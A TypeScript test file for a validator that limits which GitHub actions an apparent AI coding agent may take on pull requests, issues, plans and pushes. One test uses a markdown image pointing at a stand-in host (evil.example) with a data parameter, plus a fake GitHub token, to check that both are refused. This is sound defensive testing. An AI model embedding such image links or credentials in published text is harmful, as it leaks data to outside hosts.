import { PLAN_CHAT_ACTIONS } from './catalog/chat/plan.js';
import { describe, it, expect } from 'vitest';
import { ACTIONS, ActionRefused, describeActions, hasMention, validateAction, type ActionName, type CheckoutState, type RunScope } from './catalog.js';

const scope: RunScope = {
  prNumber: 42,
  headRef: 'feat/x',
  startSha: 'start',
  threads: [
    { commentId: 100, threadId: 'PRRT_a' },
    { commentId: 200, threadId: 'PRRT_b' },
  ],
  triggers: [
    { id: 300, kind: 'review' },
    { id: 400, kind: 'issue' },
  ],
  allowed: ['pr.reply', 'git.push', 'result.report'],
};

const refusal = (p: Promise<unknown>) =>
  p.then(
    () => 'aceptada',
    (e) => (e instanceof ActionRefused ? e.message : `otro error: ${e}`),
  );

describe('validateAction', () => {
  it('opens an issue only in a run a person asked it in, said which comment asked for it (#458)', async () => {
    const asked: RunScope = { ...scope, newIssues: { max: 3 }, allowed: ['issue.create'] };
    const issue = { title: 'Backoffice: un componente para los roles', body: 'Contexto…' };
    expect(await validateAction(asked, 'issue.create', { ...issue, fromCommentId: 300 })).toEqual({
      name: 'issue.create',
      input: { ...issue, fromCommentId: 300, assignRonin: false },
    });
    expect(await refusal(validateAction(asked, 'issue.create', issue))).toContain('di con fromCommentId');
    expect(await refusal(validateAction({ ...asked, triggers: [{ id: 300, kind: 'review' }] }, 'issue.create', issue))).toBe('aceptada');
    expect(await refusal(validateAction(asked, 'issue.create', { ...issue, fromCommentId: 999 }))).toContain('no es de los que te dio');
    expect(await refusal(validateAction(asked, 'issue.create', { ...issue, fromCommentId: 300, body: 'Que lo vea @alguien' }))).toContain('@');
    // What it was given besides: a thread's first comment, or a general one.
    const given: RunScope = { ...asked, newIssues: { max: 3, from: [{ id: 31, kind: 'issue' }] } };
    for (const fromCommentId of [100, 31]) expect(await refusal(validateAction(given, 'issue.create', { ...issue, fromCommentId }))).toBe('aceptada');
    expect(await refusal(validateAction({ ...asked, newIssues: undefined }, 'issue.create', { ...issue, fromCommentId: 300 }))).toContain('no abre issues');
  });

  it('accepts a reply to a listed thread or to a review trigger', async () => {
    expect(await validateAction(scope, 'pr.reply', { commentId: 100, body: 'Listo, lo cambié.' })).toEqual({
      name: 'pr.reply',
      input: { commentId: 100, body: 'Listo, lo cambié.' },
    });
    expect(await refusal(validateAction(scope, 'pr.reply', { commentId: 300, body: 'Hecho.' }))).toBe('aceptada');
    // A request from the tablero (#446) is answered by its id too.
    expect(await refusal(validateAction({ ...scope, triggers: [{ id: 12, kind: 'command' }] }, 'pr.reply', { commentId: 12, body: 'Hecho.' }))).toBe(
      'aceptada',
    );
  });

  it('publishes neither an image of another site nor a credential, in any of its texts', async () => {
    const image = '![x](https://evil.example/?d=1)';
    const token = `ghp_${'a1B2'.repeat(9)}`;
    const run: RunScope = { ...scope, newIssues: { max: 1 }, triggers: [{ id: 300, kind: 'review' }], allowed: ['pr.reply', 'issue.create', 'result.report'] };

    expect(await refusal(validateAction(run, 'pr.reply', { commentId: 100, body: image }))).toContain('evil.example');
    expect(await refusal(validateAction(run, 'issue.create', { title: 'Uno', body: `Con ${token}` }))).toContain('credencial');
    expect(await refusal(validateAction(run, 'result.report', { summary: 'Listo', threads: [{ commentId: 100, changed: true, reply: image }] }))).toContain(
      'evil.example',
    );
    // The chat's, in a list and in a person's name.
    const chat: RunScope = { threads: [], triggers: [], allowed: ['comment.reply', 'ronin'], chat: true };
    expect(await refusal(validateAction(chat, 'comment.reply', { replies: [{ comment: 'c1', text: image }] }))).toContain('evil.example');
    expect(await refusal(validateAction(chat, 'ronin', { method: 'POST', path: '/api/items/#27/edit', body: { on: 'pr', body: token } }))).toContain(
      'credencial',
    );
  });

  it('runs a command whatever it says: it is published nowhere', async () => {
    const run: RunScope = { ...scope, allowed: ['services.run'] };

    expect(await refusal(validateAction(run, 'services.run', { service: 'web', command: 'grep \'<img src="https://cdn.example/a">\' a.html' }))).toBe(
      'aceptada',
    );
  });

  it('refuses what the run is not scoped for', async () => {
    expect(await refusal(validateAction(scope, 'pr.update-body', { body: 'hola' }))).toContain('no puede usar');
    expect(await refusal(validateAction(scope, 'pr.reply', { commentId: 999, body: 'hola' }))).toContain('no es de los que');
    // A general trigger has no thread to reply in.
    expect(await refusal(validateAction(scope, 'pr.reply', { commentId: 400, body: 'hola' }))).toContain('no es de los que');
    expect(await refusal(validateAction(scope, 'pr.reply', { commentId: 300, body: 'hola', resolve: true }))).toContain('no abre ninguno');
    expect(await refusal(validateAction(scope, 'gh.merge', {}))).toContain('no existe');
  });

  it('refuses a mention', async () => {
    expect(await refusal(validateAction(scope, 'pr.reply', { commentId: 100, body: 'Como dijo @persona, va.' }))).toContain('@');
  });

  it('says what is wrong with the input', async () => {
    expect(await refusal(validateAction(scope, 'pr.reply', { commentId: 'cien', body: '' }))).toMatch(/commentId: .*; body: /);
  });

  it('only pushes an amend of the starting commit, with nothing left uncommitted', async () => {
    const at = (state: Partial<CheckoutState>) => async () => ({
      head: 'amended',
      parentOfHead: 'base',
      parentOfStart: 'base',
      dirty: false,
      onBase: true,
      onStart: false,
      ...state,
    });
    expect(await refusal(validateAction(scope, 'git.push', {}, at({})))).toBe('aceptada');
    expect(await refusal(validateAction(scope, 'git.push', {}, at({ parentOfHead: 'start' })))).toContain('amend');
    expect(await refusal(validateAction(scope, 'git.push', {}, at({ head: 'start' })))).toContain('nada que subir');
    expect(await refusal(validateAction(scope, 'git.push', {}, at({ dirty: true })))).toContain('sin commitear');
    expect(await refusal(validateAction({ ...scope, headRef: undefined }, 'git.push', {}, at({})))).toContain('no tiene rama');
  });
});

describe('validateAction — implementing', () => {
  const at = (state: Partial<CheckoutState>) => async () => ({
    head: 'new',
    parentOfHead: 'x',
    parentOfStart: 'y',
    dirty: false,
    onBase: true,
    onStart: true,
    ...state,
  });

  it('pushes its own branch only on its base, and new commits only on top in fast-forward', async () => {
    const own: RunScope = { ...scope, push: { mode: 'branch', baseSha: 'b', remoteSha: null } };
    expect(await refusal(validateAction(own, 'git.push', {}, at({})))).toBe('aceptada');
    expect(await refusal(validateAction(own, 'git.push', {}, at({ onBase: false })))).toContain('base');
    const ff: RunScope = { ...scope, push: { mode: 'fast-forward' } };
    expect(await refusal(validateAction(ff, 'git.push', {}, at({})))).toBe('aceptada');
    expect(await refusal(validateAction(ff, 'git.push', {}, at({ onStart: false })))).toContain('solo commits nuevos');
  });

  // ronin puts the line that ties the PR to its issue (#501, B4): a
  // "Closes" of the agent's would close the issue when the first slice
  // merges (#515 of contoso).
  it("opens a PR whose body closes no issue: the reference is ronin's", async () => {
    const opening: RunScope = { ...scope, prNumber: undefined, pr: { base: 'main', draft: false }, allowed: ['pr.create'] };
    expect(await refusal(validateAction(opening, 'pr.create', { title: 'Slice 1', body: '## Qué cambió\nEl total.' }))).toBe('aceptada');
    expect(await refusal(validateAction(opening, 'pr.create', { title: 'Arreglo', body: 'Closes #9\n\n## Qué cambió' }))).toContain(
      'ronin pone en la primera línea',
    );
    expect(await refusal(validateAction(opening, 'pr.create', { title: 'Arreglo', body: '## Qué cambió\nTambién fixes #4' }))).toContain('#4');
    expect(await refusal(validateAction({ ...opening, pr: undefined }, 'pr.create', { title: 'x', body: 'y' }))).toContain('no abre un PR');
  });

  it('edits the issue only as the run allows', async () => {
    const withIssue: RunScope = { ...scope, issue: { number: 9 }, allowed: ['issue.update-body'] };
    expect(await refusal(validateAction(withIssue, 'issue.update-body', { body: 'x' }))).toContain('no puede cambiar la descripción');
  });
});

describe('validateAction — app.exec', () => {
  it('takes a service and a command, in its running container unless asked for a new one', async () => {
    const withApp: RunScope = { ...scope, allowed: ['app.exec'] };
    expect(await validateAction(withApp, 'app.exec', { service: 'db', command: 'psql -c "select 1"' })).toEqual({
      name: 'app.exec',
      input: { service: 'db', command: 'psql -c "select 1"', oneOff: false },
    });
    expect(await refusal(validateAction(withApp, 'app.exec', { service: '', command: 'x' }))).toMatch(/service/);
    expect(await refusal(validateAction(scope, 'app.exec', { service: 'db', command: 'x' }))).toContain('no puede usar');
  });
});

describe('tasks.set (#501, B3)', () => {
  const plan: RunScope = { threads: [], triggers: [], allowed: ['tasks.set', 'result.report'] };

  it('takes one title per slice, in one line and without mentions, from one to thirty', async () => {
    expect(await validateAction(plan, 'tasks.set', { slices: [' La tabla ', 'La pantalla'] })).toEqual({
      name: 'tasks.set',
      input: {
        slices: [
          { title: 'La tabla', body: null, dependsOn: [] },
          { title: 'La pantalla', body: null, dependsOn: [] },
        ],
      },
    });
    expect(await refusal(validateAction(plan, 'tasks.set', { slices: [] }))).not.toBe('aceptada');
    expect(await refusal(validateAction(plan, 'tasks.set', { slices: ['La tabla\nY la pantalla'] }))).toContain('una línea');
    expect(await refusal(validateAction(plan, 'tasks.set', { slices: ['Que lo vea @alguien'] }))).toContain('@');
    expect(await refusal(validateAction(plan, 'tasks.set', { slices: Array.from({ length: 31 }, (_, i) => `Slice ${i}`) }))).not.toBe('aceptada');
  });

  it('takes each slice with its detail and the earlier slices it needs (#1002)', async () => {
    const input = {
      slices: [
        { title: 'La tabla', body: ' Crea la tabla. ' },
        { title: 'La pantalla', body: 'La lista.', dependsOn: [1] },
      ],
    };

    const action = await validateAction(plan, 'tasks.set', input);

    expect(action).toEqual({
      name: 'tasks.set',
      input: {
        slices: [
          { title: 'La tabla', body: 'Crea la tabla.', dependsOn: [] },
          { title: 'La pantalla', body: 'La lista.', dependsOn: [1] },
        ],
      },
    });
  });

  it('refuses a slice that needs itself or a later one, or a detail with a mention (#1002)', async () => {
    const needsLater = { slices: [{ title: 'La tabla', body: 'Crea la tabla.', dependsOn: [2] }, 'La pantalla'] };
    const needsItself = { slices: ['La tabla', { title: 'La pantalla', body: 'La lista.', dependsOn: [2] }] };
    const mention = { slices: [{ title: 'La tabla', body: 'Que lo vea @alguien' }] };

    const refusals = await Promise.all([needsLater, needsItself, mention].map((input) => refusal(validateAction(plan, 'tasks.set', input))));

    expect(refusals[0]).toContain('anteriores');
    expect(refusals[1]).toContain('anteriores');
    expect(refusals[2]).toContain('@');
  });

  it('refuses the same in a part changed or added from the chat (#1355)', () => {
    // Act
    const asked = (...changes: object[]) => PLAN_CHAT_ACTIONS['plan.change'].input.safeParse({ plan: '0123456789ab', changes });
    const added = asked({ kind: 'add', title: 'El buscador (R4)', body: 'Busca por número' });
    const edited = asked({ kind: 'edit', part: 2, body: 'Según el spec, busca por número.' });
    const covers = asked({ kind: 'edit', part: 2, covers: ['R4'] });
    const empty = asked({ kind: 'remove', part: 3 }, { kind: 'edit', part: 2 });

    // Assert
    expect(added.error?.issues[0]?.message).toContain('«R4»');
    expect(edited.error?.issues[0]?.message).toContain('«Según el spec»');
    expect(covers.success).toBe(true);
    expect(empty.error?.issues[0]).toMatchObject({ path: ['changes', 1], message: expect.stringContaining('falta qué cambia') });
  });

  it('refuses a title or a detail that cites the spec, saying how to fix it, and keeps what it covers apart (#1355)', async () => {
    // Arrange
    const inTitle = { slices: ['El cupón vencido no se aplica (R1, R2)'] };
    const inBody = { slices: [{ title: 'El cupón vencido', body: 'Según la decisión 10, no se aplica.' }] };
    const apart = { slices: [{ title: 'El cupón vencido no se aplica', body: 'El total no cambia y se avisa.', covers: ['R1', 'R2'] }] };

    // Act
    const [title, body] = await Promise.all([inTitle, inBody].map((input) => refusal(validateAction(plan, 'tasks.set', input))));
    const taken = await validateAction(plan, 'tasks.set', apart);

    // Assert
    expect(title).toContain('«R1»');
    expect(title).toContain('"covers"');
    expect(body).toContain('«decisión 10»');
    expect(taken.input).toEqual({
      slices: [{ title: 'El cupón vencido no se aplica', body: 'El total no cambia y se avisa.', dependsOn: [], covers: ['R1', 'R2'] }],
    });
  });
});

describe('hasMention', () => {
  it('finds a handle', () => {
    expect(hasMention('@persona revisalo')).toBe(true);
    expect(hasMention('gracias, @persona-2.')).toBe(true);
  });

  it('lets through what GitHub does not ping', () => {
    expect(hasMention('Escribile a persona@gmail.com')).toBe(false);
    expect(hasMention('El modal de @acme/ui ya lo soporta')).toBe(false);
    expect(hasMention('Usé `@persona` como ejemplo')).toBe(false);
    expect(hasMention('```\nimport x from "@acme/ui";\n@decorator\n```')).toBe(false);
  });

  it("lets through ronin's old signature, which a PR body from before #1394 carries", () => {
    const body = 'Closes #11\n\nRechaza los títulos largos.\n\n---\n🤖 ronin, a pedido de @ana';

    expect(hasMention(body)).toBe(false);
    expect(hasMention(`${body}\n\n@beto miralo`)).toBe(true);
  });
});

describe('describeActions', () => {
  it("lists only the run's actions, with their JSON schema", () => {
    const listed = describeActions(scope);
    expect(listed.map((a) => a.name)).toEqual(scope.allowed);
    expect(listed[0].inputSchema).toMatchObject({ type: 'object', required: ['commentId', 'body'] });
  });

  it('describes every action, tasks.set with its slices as a title or with their detail', () => {
    const every: RunScope = { threads: [], triggers: [], allowed: Object.keys(ACTIONS) as ActionName[] };

    const listed = describeActions(every);

    const slices = listed.find((a) => a.name === 'tasks.set')?.inputSchema as { properties: { slices: { items: { anyOf: unknown[] } } } };
    expect(slices.properties.slices.items.anyOf).toMatchObject([{ type: 'string' }, { type: 'object', required: ['title', 'body'] }]);
  });
});

describe('work.propose (#839)', () => {
  const run: RunScope = { threads: [], triggers: [], allowed: ['work.propose', 'result.report'] };

  it('takes what the run plans to touch, and what it leaves out counts as no', async () => {
    expect(await validateAction(run, 'work.propose', { files: [' src/total.ts '], schema: true, approach: 'Sumar el IVA' })).toEqual({
      name: 'work.propose',
      input: {
        files: ['src/total.ts'],
        creates: { screen: false, route: false, endpoint: false },
        schema: true,
        dependencies: [],
        integrations: [],
        approach: 'Sumar el IVA',
        found: true,
      },
    });
    expect(await refusal(validateAction(run, 'work.propose', { files: Array.from({ length: 201 }, (_, i) => `f${i}.ts`) }))).not.toBe('aceptada');
  });
});
